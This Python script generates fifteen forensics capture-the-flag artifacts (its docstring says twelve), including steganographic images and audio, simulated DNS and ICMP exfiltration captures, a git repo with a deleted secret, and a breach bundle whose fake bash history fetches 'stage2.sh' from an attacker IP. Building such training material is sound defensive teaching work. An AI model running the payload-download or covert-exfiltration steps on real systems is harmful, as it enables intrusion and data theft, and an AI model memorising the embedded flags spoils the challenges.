#!/usr/bin/env python3
"""Generate 12 authentic CTF Forensics binary challenge artifacts using Python stdlib only."""

from __future__ import annotations

import base64
import hashlib
import io
import json
import os
import random
import shutil
import struct
import subprocess
import tarfile
import tempfile
import wave
import zipfile
import zlib
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
ARTIFACTS_DIR = ROOT / "data" / "artifacts"
PUBLIC_ARTIFACTS_DIR = ROOT / "client" / "public" / "artifacts"


def png_chunk(chunk_type: bytes, data: bytes) -> bytes:
    crc = zlib.crc32(chunk_type + data) & 0xFFFFFFFF
    return struct.pack(">I", len(data)) + chunk_type + data + struct.pack(">I", crc)


def make_png(width: int, height: int, pixels_rgb: list[tuple[int, int, int]], text_chunks: dict[str, str] | None = None) -> bytes:
    ihdr = struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0)
    raw = bytearray()
    for y in range(height):
        raw.append(0)  # filter type 0
        for x in range(width):
            r, g, b = pixels_rgb[y * width + x]
            raw.extend((r & 0xFF, g & 0xFF, b & 0xFF))
    idat = zlib.compress(bytes(raw), level=6)
    chunks = [b"\x89PNG\r\n\x1a\n", png_chunk(b"IHDR", ihdr)]
    if text_chunks:
        for k, v in text_chunks.items():
            chunks.append(png_chunk(b"tEXt", k.encode("latin1") + b"\x00" + v.encode("latin1")))
    chunks.append(png_chunk(b"IDAT", idat))
    chunks.append(png_chunk(b"IEND", b""))
    return b"".join(chunks)


def ip_checksum(header: bytes) -> int:
    if len(header) % 2 == 1:
        header += b"\x00"
    total = 0
    for i in range(0, len(header), 2):
        total += (header[i] << 8) + header[i + 1]
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def tcp_checksum(src_ip: bytes, dst_ip: bytes, tcp_seg: bytes) -> int:
    pseudo = src_ip + dst_ip + struct.pack("!BBH", 0, 6, len(tcp_seg))
    return ip_checksum(pseudo + tcp_seg)


def udp_checksum(src_ip: bytes, dst_ip: bytes, udp_seg: bytes) -> int:
    pseudo = src_ip + dst_ip + struct.pack("!BBH", 0, 17, len(udp_seg))
    cs = ip_checksum(pseudo + udp_seg)
    return 0xFFFF if cs == 0 else cs


def eth_ipv4_packet(src_mac: bytes, dst_mac: bytes, src_ip: bytes, dst_ip: bytes, proto: int, payload: bytes, ip_id: int = 1) -> bytes:
    eth = dst_mac + src_mac + struct.pack("!H", 0x0800)
    total_len = 20 + len(payload)
    ip_no_csum = struct.pack(
        "!BBHHHBBH4s4s",
        0x45,
        0,
        total_len,
        ip_id & 0xFFFF,
        0x4000,
        64,
        proto,
        0,
        src_ip,
        dst_ip,
    )
    csum = ip_checksum(ip_no_csum)
    ip_hdr = ip_no_csum[:10] + struct.pack("!H", csum) + ip_no_csum[12:]
    return eth + ip_hdr + payload


def build_tcp_segment(src_ip: bytes, dst_ip: bytes, sport: int, dport: int, seq: int, ack: int, flags: int, payload: bytes = b"") -> bytes:
    hdr_no_csum = struct.pack("!HHIIBBHHH", sport, dport, seq, ack, 0x50, flags, 64240, 0, 0)
    csum = tcp_checksum(src_ip, dst_ip, hdr_no_csum + payload)
    return hdr_no_csum[:16] + struct.pack("!H", csum) + hdr_no_csum[18:] + payload


def build_udp_segment(src_ip: bytes, dst_ip: bytes, sport: int, dport: int, payload: bytes) -> bytes:
    length = 8 + len(payload)
    hdr_no_csum = struct.pack("!HHHH", sport, dport, length, 0)
    csum = udp_checksum(src_ip, dst_ip, hdr_no_csum + payload)
    return struct.pack("!HHHH", sport, dport, length, csum) + payload


def write_pcap(path: Path, packets: list[tuple[int, int, bytes]]) -> None:
    # Standard libpcap v2.4 little-endian header, Ethernet linktype=1
    global_hdr = struct.pack("<IHHIIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)
    with path.open("wb") as f:
        f.write(global_hdr)
        for ts_sec, ts_usec, pkt in packets:
            rec_hdr = struct.pack("<IIII", ts_sec, ts_usec, len(pkt), len(pkt))
            f.write(rec_hdr)
            f.write(pkt)


def gen_01_hidden_strings(out_dir: Path) -> Path:
    rng = random.Random(101)
    flag = "TRACE{str1ngs_and_b4s364_f1rst}"
    b64 = base64.b64encode(flag.encode()).decode()
    noise_a = bytes(rng.randrange(0, 256) for _ in range(1400))
    noise_b = bytes(rng.randrange(0, 256) for _ in range(1400))
    decoy = b"\n[BOOT] TraceLab Telemetry v1.4\nFAKE_FLAG=TRACE{not_this_decoy}\nNOTE=Check encoded operator token below\n"
    payload = f"OPERATOR_TOKEN={b64}\n".encode()
    data = noise_a + decoy + noise_b + payload + bytes(rng.randrange(0, 256) for _ in range(512))
    p = out_dir / "01_hidden_strings.bin"
    p.write_bytes(data)
    return p


def gen_02_magic_corrupt(out_dir: Path) -> Path:
    # Draw crisp 160x48 badge with tEXt chunk containing the flag
    w, h = 160, 48
    pixels = []
    for y in range(h):
        for x in range(w):
            if 4 <= x < w - 4 and 4 <= y < h - 4:
                if (x // 8 + y // 8) % 2 == 0:
                    pixels.append((26, 78, 138))
                else:
                    pixels.append((34, 102, 178))
            else:
                pixels.append((245, 158, 11))
    valid_png = make_png(
        w,
        h,
        pixels,
        text_chunks={
            "Title": "Evidence Badge #02",
            "Flag": "TRACE{f1x_th3_png_m4g1c_byt3s}",
            "Hint": "Repair the first 8 bytes to 89 50 4E 47 0D 0A 1A 0A",
        },
    )
    corrupted = b"\x00\x00\x00\x00\r\n\x1a\n" + valid_png[8:]
    p = out_dir / "02_magic_corrupt.png"
    p.write_bytes(corrupted)
    return p


def gen_03_exif_dossier(out_dir: Path) -> Path:
    # Minimal valid JPEG (1x1 pixel) with COM (0xFFFE) marker containing hex-encoded flag
    hex_flag = "TRACE{m3t4d4t4_n3v3r_l13s}".encode().hex()
    comment = f"CaseNote: inspector_ref={hex_flag}".encode("ascii")
    com_marker = b"\xff\xfe" + struct.pack(">H", len(comment) + 2) + comment

    # Standard tiny 1x1 JPEG segments
    soi = b"\xff\xd8"
    app0 = b"\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
    dqt = (
        b"\xff\xdb\x00\x43\x00"
        + bytes([16, 11, 10, 16, 24, 40, 51, 61, 12, 12, 14, 19, 26, 58, 60, 55,
                 14, 13, 16, 24, 40, 57, 69, 56, 14, 17, 22, 29, 51, 87, 80, 62,
                 18, 22, 37, 56, 68, 109, 103, 77, 24, 35, 55, 64, 81, 104, 113, 92,
                 49, 64, 78, 87, 103, 121, 120, 101, 72, 92, 95, 98, 112, 100, 103, 99])
    )
    sof0 = b"\xff\xc0\x00\x0b\x08\x00\x01\x00\x01\x01\x01\x11\x00"
    dht_dc = b"\xff\xc4\x00\x1f\x00\x00\x01\x05\x01\x01\x01\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b"
    dht_ac = b"\xff\xc4\x00\x24\x10\x00\x02\x01\x03\x03\x02\x04\x03\x05\x05\x04\x04\x00\x00\x01}\x01\x02\x03\x00\x04\x11\x05\x12!1A\x06\x13Qa\x07\"q\x142\x81\x91\xa1"
    # Truncated canonical DHT_AC replaced with minimal valid baseline DHT for 1x1 DC-only scan
    dht_ac_min = b"\xff\xc4\x00\x15\x10\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
    sos = b"\xff\xda\x00\x08\x01\x01\x00\x00?\x00\xf8\x3f"
    eoi = b"\xff\xd9"
    _ = dht_ac  # unused
    jpeg = soi + app0 + com_marker + dqt + sof0 + dht_dc + dht_ac_min + sos + eoi
    p = out_dir / "03_exif_dossier.jpg"
    p.write_bytes(jpeg)
    return p


def gen_04_polyglot_archive(out_dir: Path) -> Path:
    w, h = 64, 64
    pixels = [((x * 4) % 255, (y * 4) % 255, 160) for y in range(h) for x in range(w)]
    png_bytes = make_png(w, h, pixels, text_chunks={"Description": "Just a calm gradient... or is it?"})

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("evidence/readme.txt", "Polyglot ZIP appended right after PNG IEND chunk.\n")
        zf.writestr("evidence/flag.txt", "TRACE{p0lygl0t_z1p_aft3r_13nd}\n")
    p = out_dir / "04_polyglot_archive.png"
    p.write_bytes(png_bytes + buf.getvalue())
    return p


def gen_05_lsb_pixels(out_dir: Path) -> Path:
    rng = random.Random(505)
    w, h = 256, 64
    pixels = [(rng.randrange(20, 220), rng.randrange(20, 220), rng.randrange(20, 220)) for _ in range(w * h)]
    secret = b"TRACE{lsb_r3d_ch4nn3l_s3cr3t}\x00"
    bits = []
    for byte in secret:
        for bit_idx in range(7, -1, -1):
            bits.append((byte >> bit_idx) & 1)
    for i, bit in enumerate(bits):
        r, g, b = pixels[i]
        pixels[i] = ((r & 0xFE) | bit, g, b)
    png_bytes = make_png(w, h, pixels, text_chunks={"Comment": "Row 0, Red channel LSB, MSB-first per byte."})
    p = out_dir / "05_lsb_pixels.png"
    p.write_bytes(png_bytes)
    return p


def gen_06_secret_wave(out_dir: Path) -> Path:
    import math

    sample_rate = 16000
    duration_samples = 8000
    secret = b"TRACE{w4v_lsb_aud10_st3g0}\x00"
    bits = []
    for byte in secret:
        for bit_idx in range(7, -1, -1):
            bits.append((byte >> bit_idx) & 1)

    samples = []
    for i in range(duration_samples):
        val = int(12000 * math.sin(2 * math.pi * 440.0 * i / sample_rate))
        if i < len(bits):
            val = (val & ~1) | bits[i]
        samples.append(val)

    raw_audio = struct.pack(f"<{len(samples)}h", *samples)
    buf = io.BytesIO()
    with wave.open(buf, "wb") as wf:
        wf.setnchannels(1)
        wf.setsampwidth(2)
        wf.setframerate(sample_rate)
        wf.writeframes(raw_audio)

    wav_bytes = buf.getvalue()
    # Append valid RIFF LIST/INFO chunk so exiftool/strings show hint
    info_text = b"16-bit PCM LSB steganography on sample index 0..N (MSB-first)\x00"
    if len(info_text) % 2 == 1:
        info_text += b"\x00"
    icmt = b"ICMT" + struct.pack("<I", len(info_text)) + info_text
    list_chunk = b"LIST" + struct.pack("<I", 4 + len(icmt)) + b"INFO" + icmt
    new_size = struct.unpack("<I", wav_bytes[4:8])[0] + len(list_chunk)
    final_wav = wav_bytes[:4] + struct.pack("<I", new_size) + wav_bytes[8:] + list_chunk

    p = out_dir / "06_secret_wave.wav"
    p.write_bytes(final_wav)
    return p


def gen_07_http_leak(out_dir: Path) -> Path:
    mac_cli = bytes.fromhex("0242ac110002")
    mac_srv = bytes.fromhex("0242ac110003")
    ip_cli = bytes([192, 168, 50, 10])
    ip_srv = bytes([10, 10, 0, 80])

    pkts: list[tuple[int, int, bytes]] = []
    c_seq = 1000
    s_seq = 5000
    sport, dport = 49152, 80

    # TCP 3-way handshake
    syn = build_tcp_segment(ip_cli, ip_srv, sport, dport, c_seq, 0, 0x02)
    pkts.append((1700000100, 1000, eth_ipv4_packet(mac_cli, mac_srv, ip_cli, ip_srv, 6, syn, 1)))
    synack = build_tcp_segment(ip_srv, ip_cli, dport, sport, s_seq, c_seq + 1, 0x12)
    pkts.append((1700000100, 2000, eth_ipv4_packet(mac_srv, mac_cli, ip_srv, ip_cli, 6, synack, 2)))
    c_seq += 1
    s_seq += 1
    ack = build_tcp_segment(ip_cli, ip_srv, sport, dport, c_seq, s_seq, 0x10)
    pkts.append((1700000100, 3000, eth_ipv4_packet(mac_cli, mac_srv, ip_cli, ip_srv, 6, ack, 3)))

    body = b"filename=secret_backup.txt&payload=TRACE{httP_pl41nt3xt_l34k}\n"
    http_req = (
        f"POST /upload HTTP/1.1\r\nHost: backup.internal\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n\r\n".encode()
        + body
    )
    req_seg = build_tcp_segment(ip_cli, ip_srv, sport, dport, c_seq, s_seq, 0x18, http_req)
    pkts.append((1700000100, 5000, eth_ipv4_packet(mac_cli, mac_srv, ip_cli, ip_srv, 6, req_seg, 4)))
    c_seq += len(http_req)

    http_resp = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK"
    resp_seg = build_tcp_segment(ip_srv, ip_cli, dport, sport, s_seq, c_seq, 0x18, http_resp)
    pkts.append((1700000100, 8000, eth_ipv4_packet(mac_srv, mac_cli, ip_srv, ip_cli, 6, resp_seg, 5)))
    s_seq += len(http_resp)

    fin = build_tcp_segment(ip_cli, ip_srv, sport, dport, c_seq, s_seq, 0x11)
    pkts.append((1700000100, 9000, eth_ipv4_packet(mac_cli, mac_srv, ip_cli, ip_srv, 6, fin, 6)))

    p = out_dir / "07_http_leak.pcap"
    write_pcap(p, pkts)
    return p


def dns_qname(domain: str) -> bytes:
    out = bytearray()
    for label in domain.split("."):
        b = label.encode("ascii")
        out.append(len(b))
        out.extend(b)
    out.append(0)
    return bytes(out)


def gen_08_dns_exfil(out_dir: Path) -> Path:
    mac_cli = bytes.fromhex("0242ac110011")
    mac_dns = bytes.fromhex("0242ac110053")
    ip_cli = bytes([192, 168, 50, 22])
    ip_dns = bytes([8, 8, 8, 8])

    flag_hex = "TRACE{dns_tunn3l_3xf1l_c4ught}".encode().hex()
    chunks = [flag_hex[i : i + 8] for i in range(0, len(flag_hex), 8)]

    pkts: list[tuple[int, int, bytes]] = []
    # Add two decoy queries and the exfil sequence
    domains = ["cdn.ubuntu.com"] + [f"{c}.exfil.tracelab.local" for c in chunks] + ["ntp.ubuntu.com"]
    for idx, dom in enumerate(domains):
        txid = 0x4100 + idx
        dns_hdr = struct.pack("!HHHHHH", txid, 0x0100, 1, 0, 0, 0)
        dns_body = dns_qname(dom) + struct.pack("!HH", 1, 1)  # Type A, Class IN
        udp = build_udp_segment(ip_cli, ip_dns, 54000 + idx, 53, dns_hdr + dns_body)
        pkts.append((1700000200 + idx, 1500, eth_ipv4_packet(mac_cli, mac_dns, ip_cli, ip_dns, 17, udp, 10 + idx)))

    p = out_dir / "08_dns_exfil.pcap"
    write_pcap(p, pkts)
    return p


def gen_09_usb_keylogger(out_dir: Path) -> Path:
    # Standard USB HID Boot Keyboard Usage IDs encapsulated in UDP port 31337 packets for clean pcap inspection
    # Format: 8-byte HID report [modifier, reserved, keycode1, 0, 0, 0, 0, 0]
    usage_map = {
        **{chr(ord("a") + i): (0x00, 0x04 + i) for i in range(26)},
        **{chr(ord("A") + i): (0x02, 0x04 + i) for i in range(26)},
        "1": (0x00, 0x1E),
        "2": (0x00, 0x1F),
        "3": (0x00, 0x20),
        "4": (0x00, 0x21),
        "5": (0x00, 0x22),
        "6": (0x00, 0x23),
        "7": (0x00, 0x24),
        "8": (0x00, 0x25),
        "9": (0x00, 0x26),
        "0": (0x00, 0x27),
        "_": (0x02, 0x2D),
        "{": (0x02, 0x2F),
        "}": (0x02, 0x30),
    }

    flag = "TRACE{h1d_k3ystr0k3_r3pl4y}"
    mac_a = bytes.fromhex("0242ac110077")
    mac_b = bytes.fromhex("0242ac110088")
    ip_a = bytes([172, 16, 0, 5])
    ip_b = bytes([172, 16, 0, 99])

    pkts: list[tuple[int, int, bytes]] = []
    ts = 1700000300
    for idx, ch in enumerate(flag):
        mod, code = usage_map[ch]
        report = struct.pack("8B", mod, 0, code, 0, 0, 0, 0, 0)
        udp = build_udp_segment(ip_a, ip_b, 41000, 31337, report)
        pkts.append((ts, idx * 20000, eth_ipv4_packet(mac_a, mac_b, ip_a, ip_b, 17, udp, 100 + idx * 2)))
        release = b"\x00" * 8
        udp_rel = build_udp_segment(ip_a, ip_b, 41000, 31337, release)
        pkts.append((ts, idx * 20000 + 8000, eth_ipv4_packet(mac_a, mac_b, ip_a, ip_b, 17, udp_rel, 101 + idx * 2)))

    p = out_dir / "09_usb_keylogger.pcap"
    write_pcap(p, pkts)
    return p


def gen_10_carved_disk(out_dir: Path) -> Path:
    rng = random.Random(1010)
    image = bytearray(rng.randrange(0, 256) for _ in range(65536))
    # Boot sector signature + descriptive markers
    header_msg = b"TRACELAB_FS_IMG\x00SECTOR_SIZE=512\x00STATUS=DELETED_INODES_PRESENT\x00"
    image[0 : len(header_msg)] = header_msg
    image[510:512] = b"\x55\xaa"

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("deleted_report.txt", "Recovered deleted sector archive.\nFlag: TRACE{c4rv1ng_r4w_s3ct0rs}\n")
    zip_bytes = buf.getvalue()
    offset = 0x6400
    image[offset : offset + len(zip_bytes)] = zip_bytes

    p = out_dir / "10_carved_disk.img"
    p.write_bytes(bytes(image))
    return p


def gen_11_git_history(out_dir: Path) -> Path:
    with tempfile.TemporaryDirectory() as tmp:
        repo = Path(tmp) / "audit-repo"
        repo.mkdir()
        env = {
            **os.environ,
            "GIT_AUTHOR_NAME": "Analyst",
            "GIT_AUTHOR_EMAIL": "analyst@tracelab.local",
            "GIT_COMMITTER_NAME": "Analyst",
            "GIT_COMMITTER_EMAIL": "analyst@tracelab.local",
        }
        subprocess.run(["git", "init", "-b", "main"], cwd=repo, env=env, check=True, stdout=subprocess.DEVNULL)
        (repo / "README.md").write_text("# Internal Audit Service\nClean config repository.\n", encoding="utf-8")
        (repo / "credentials.env").write_text("API_SECRET=TRACE{g1t_h1st0ry_f0r3v3r}\n", encoding="utf-8")
        subprocess.run(["git", "add", "."], cwd=repo, env=env, check=True)
        subprocess.run(["git", "commit", "-m", "initial commit"], cwd=repo, env=env, check=True, stdout=subprocess.DEVNULL)
        (repo / "credentials.env").unlink()
        subprocess.run(["git", "add", "-A"], cwd=repo, env=env, check=True)
        subprocess.run(["git", "commit", "-m", "oops remove temp file"], cwd=repo, env=env, check=True, stdout=subprocess.DEVNULL)

        p = out_dir / "11_git_history.tar.gz"
        with tarfile.open(p, "w:gz") as tf:
            tf.add(repo, arcname="audit-repo")
    return p


def gen_12_breach_bundle(out_dir: Path) -> Path:
    flag = b"TRACE{l0g_t1m3l1n3_x0r_d3c0d3}"
    xor_key = 0x42
    xored = bytes(b ^ xor_key for b in flag)
    encoded_b64 = base64.b64encode(xored).decode()

    auth_log = "\n".join([
        "Nov 06 01:12:03 srv01 sshd[1042]: Failed password for invalid user admin from 185.220.101.4 port 51200 ssh2",
        "Nov 06 01:12:19 srv01 sshd[1044]: Accepted publickey for deploy from 198.51.100.77 port 44120 ssh2",
        "Nov 06 01:14:02 srv01 sudo[1088]:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash",
    ]) + "\n"

    nginx_log = "\n".join([
        '198.51.100.77 - - [06/Nov/2026:01:13:10 +0000] "GET /health HTTP/1.1" 200 12 "-" "curl/8.4.0"',
        '198.51.100.77 - - [06/Nov/2026:01:13:45 +0000] "GET /drop/stage2.sh HTTP/1.1" 200 184 "-" "Wget/1.21"',
    ]) + "\n"

    bash_history = "\n".join([
        "id",
        "uname -a",
        "wget http://198.51.100.77/drop/stage2.sh -O /tmp/.s2",
        "# XOR single-byte key = 0x42 before base64 exfil",
        f"echo '{encoded_b64}' > /tmp/.exfil_b64",
        "rm -f /tmp/.s2",
    ]) + "\n"

    mem_strings = "\n".join([
        "[PROC pid=1088 cmd=/bin/bash]",
        "ENV: XOR_HINT_KEY=0x42",
        f"BUFFER_EXFIL={encoded_b64}",
    ]) + "\n"

    p = out_dir / "12_breach_bundle.zip"
    with zipfile.ZipFile(p, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("logs/auth.log", auth_log)
        zf.writestr("logs/nginx_access.log", nginx_log)
        zf.writestr("artifacts/bash_history", bash_history)
        zf.writestr("memory/mem_strings.dmp", mem_strings)
    return p


def gen_13_zero_width(out_dir: Path) -> Path:
    flag = b"TRACE{z3r0_w1dth_un1c0d3}"
    encoded = "".join(
        "\u200c" if ((byte >> bit) & 1) else "\u200b"
        for byte in flag
        for bit in range(7, -1, -1)
    )
    content = (
        "TraceLab Notice #13 — Unicode Forensic Inspection\n"
        f"Nothing suspicious here{encoded} — just an ordinary reminder to check byte length!\n"
        "Tip: Compare `wc -c` vs visible character count, or inspect with `xxd` / Python `repr()`.\n"
    )
    p = out_dir / "13_zero_width_note.txt"
    p.write_text(content, encoding="utf-8")
    return p


def gen_14_zip_comment(out_dir: Path) -> Path:
    flag = b"TRACE{z1p_c0mm3nt_tr1ck}"
    b32 = base64.b32encode(flag).decode("ascii")
    p = out_dir / "14_zip_comment_clue.zip"
    with zipfile.ZipFile(p, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("readme.txt", "There is no secret inside readme.txt. Inspect the archive metadata itself!\n")
        zf.comment = f"ARCHIVE_NOTE: base32_payload={b32}".encode("utf-8")
    return p


def gen_15_icmp_exfil(out_dir: Path) -> Path:
    mac_src = bytes.fromhex("0242ac110031")
    mac_dst = bytes.fromhex("0242ac110032")
    ip_src = bytes([192, 168, 10, 44])
    ip_dst = bytes([10, 0, 0, 1])

    flag = b"TRACE{1cmp_p1ng_c0v3rt_ch4nn3l}"
    chunks = [flag[i : i + 2] for i in range(0, len(flag), 2)]

    pkts: list[tuple[int, int, bytes]] = []
    for seq, chunk in enumerate(chunks, start=1):
        # ICMP Echo Request (type=8, code=0), id=0x1337, seq=seq, payload=chunk
        icmp_no_csum = struct.pack("!BBHHH", 8, 0, 0, 0x1337, seq) + chunk
        csum = ip_checksum(icmp_no_csum)
        icmp = struct.pack("!BBHHH", 8, 0, csum, 0x1337, seq) + chunk
        pkts.append((1700000400, seq * 10000, eth_ipv4_packet(mac_src, mac_dst, ip_src, ip_dst, 1, icmp, 200 + seq)))

    p = out_dir / "15_icmp_ping_exfil.pcap"
    write_pcap(p, pkts)
    return p


def main() -> None:
    if ARTIFACTS_DIR.exists():
        shutil.rmtree(ARTIFACTS_DIR)
    ARTIFACTS_DIR.mkdir(parents=True, exist_ok=True)

    generators = [
        ("lab-01-strings", gen_01_hidden_strings),
        ("lab-02-magic-png", gen_02_magic_corrupt),
        ("lab-03-exif-jpg", gen_03_exif_dossier),
        ("lab-04-polyglot-zip", gen_04_polyglot_archive),
        ("lab-05-lsb-png", gen_05_lsb_pixels),
        ("lab-06-wav-lsb", gen_06_secret_wave),
        ("lab-07-http-pcap", gen_07_http_leak),
        ("lab-08-dns-exfil", gen_08_dns_exfil),
        ("lab-09-usb-hid", gen_09_usb_keylogger),
        ("lab-10-disk-carve", gen_10_carved_disk),
        ("lab-11-git-history", gen_11_git_history),
        ("lab-12-breach-xor", gen_12_breach_bundle),
        ("lab-13-zerowidth", gen_13_zero_width),
        ("lab-14-zip-comment", gen_14_zip_comment),
        ("lab-15-icmp-exfil", gen_15_icmp_exfil),
    ]

    manifest = {}
    for lab_id, fn in generators:
        file_path = fn(ARTIFACTS_DIR)
        raw = file_path.read_bytes()
        manifest[lab_id] = {
            "filename": file_path.name,
            "size": len(raw),
            "sha256": hashlib.sha256(raw).hexdigest(),
        }
        print(f"[generated] {file_path.name} ({len(raw)} bytes) sha256={manifest[lab_id]['sha256'][:12]}...")

    (ARTIFACTS_DIR / "manifest.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")

    if PUBLIC_ARTIFACTS_DIR.exists():
        shutil.rmtree(PUBLIC_ARTIFACTS_DIR)
    shutil.copytree(ARTIFACTS_DIR, PUBLIC_ARTIFACTS_DIR)
    print(f"Wrote manifest for {len(manifest)} artifacts -> {ARTIFACTS_DIR / 'manifest.json'} (mirrored to {PUBLIC_ARTIFACTS_DIR})")


if __name__ == "__main__":
    main()
